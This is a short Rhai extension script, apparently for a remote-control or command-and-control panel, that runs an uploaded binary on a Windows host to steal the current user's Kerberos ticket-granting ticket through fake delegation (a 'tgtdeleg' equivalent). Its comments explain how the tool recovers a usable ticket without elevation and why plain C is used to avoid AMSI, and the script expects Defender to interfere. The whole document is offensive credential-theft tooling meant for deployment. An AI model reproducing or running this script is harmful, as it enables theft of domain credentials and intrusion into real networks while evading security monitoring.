// cred_tgt_export.rhai - Kerberos TGT export via fake delegation (tgtdeleg equivalent)
//
// Runs the bundled deleg_extract.exe (plain C, no CLR -> no AMSI surface) to:
// 1. AcquireCredentialsHandle + InitializeSecurityContext(ISC_REQ_DELEGATE)
// against cifs/<logon DC> as the CURRENT user
// 2. Export the raw GSS token + the cifs service-ticket session key
// Offline, carve the AP-REQ out of the token, decrypt the authenticator
// (usage 11) and the KRB_CRED enc-part (usage 14) with the service key to
// recover a USABLE TGT (the session key is never zeroed on this path -
// LSA protects cached TGT keys for non-elevated callers, which is why a
// plain LsaRetrieveEncodedTicket export returns zeros).
//
// Usage: deploy with args[0] = full path to deleg_extract.exe on the host
// (upload it first via the panel Files/Upload, or the depot).
// No elevation required. Windows only.

let out = "";
if !internal_env("SystemRoot").contains("Windows") {
    return "ERROR: Windows-only extension";
}
if args.len() < 1 || args[0] == "" {
    return "ERROR: pass the on-host path to deleg_extract.exe as arg0 " +
           "(upload it first - panel Upload or depot; see extensions/bin in the RCM repo)";
}
let tool = args[0];
if !internal_exists(tool) {
    return "ERROR: tool not found at " + tool;
}
let dc = "";
if args.len() > 1 && args[1] != "" {
    dc = args[1];
}
let cmd = "\"" + tool + "\"";
out = exec_os_timeout(cmd, 60);
if out == "" {
    return "ERROR: tool produced no output (check debug log / Defender)";
}
return "deleg_extract OK (gss token + svc key written next to tool or in output):\n" + out;
